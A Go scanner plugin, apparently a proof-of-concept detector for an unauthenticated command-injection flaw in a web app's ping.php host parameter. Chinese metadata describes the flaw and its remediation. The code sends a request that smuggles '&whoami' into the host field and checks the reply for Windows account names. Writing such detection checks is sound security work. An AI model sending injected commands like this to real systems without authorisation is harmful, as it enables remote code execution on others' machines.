//go:build ignore

// @meta:DetectMethod=real-poc

// @meta:Name=ping.php host 参数未授权命令注入 (RCE)
// @meta:Level=critical
// @meta:Verification=verified
// @meta:Description=ping.php 的 host 参数未对 Shell 元字符做过滤，使用 '&'/'|' 可拼接并执行任意 Windows 命令，无需任何认证即可访问，whoami 回显当前进程账号（实测为 Windows 管理员权限）。原扫描报告归类为“未授权访问”，实际应归类为未授权命令注入/远程代码执行。判定依据：host 参数追加 %26whoami 后响应回显账号形态（machine\user 或 nt authority）。
// @meta:Solution=禁止将用户输入拼接进 system()/exec()/shell_exec() 等命令执行函数；使用白名单校验 host 参数（仅允许合法 IP/域名），或调用 ping 时使用参数数组形式避免 shell 解释；对 Web 服务进程降权，禁用危险字符 & | ; ` $ ( ) > < 。

package main

import (
	"scan"
	"strings"
)

// baseURL 从 Flow.URL 提取 scheme://host[:port]
func baseURL(raw string) string {
	scheme := scan.URLScheme(raw)
	hp := scan.RegexExtract(raw, "^[a-zA-Z][a-zA-Z0-9+.-]*://([^/?#]+)")
	if hp == "" {
		return ""
	}
	return scheme + "://" + hp
}

func main() {
	base := baseURL(scan.Flow.URL)
	if base == "" {
		return
	}
	// 未授权命令注入：利用 & 分隔符在 ping 之后追加 whoami
	url := base + "/ping.php?host=127.0.0.1%26whoami"
	resp := scan.HTTPGet(url)
	if resp.Error != "" || resp.StatusCode == 0 {
		return
	}
	body := resp.Body
	if strings.Contains(body, "administrator") || strings.Contains(strings.ToLower(body), "nt authority") {
		scan.Report(scan.VulnFinding{
			Name:     "ping.php host 参数未授权命令注入",
			Detail:   "host 参数未过滤 & | 等 shell 元字符，未认证即可执行系统命令，whoami 回显账号信息",
			Evidence: "GET /ping.php?host=127.0.0.1%26whoami 响应回显 whoami 结果",
			Level:    "critical",
			URL:      url,
		})
	}
}
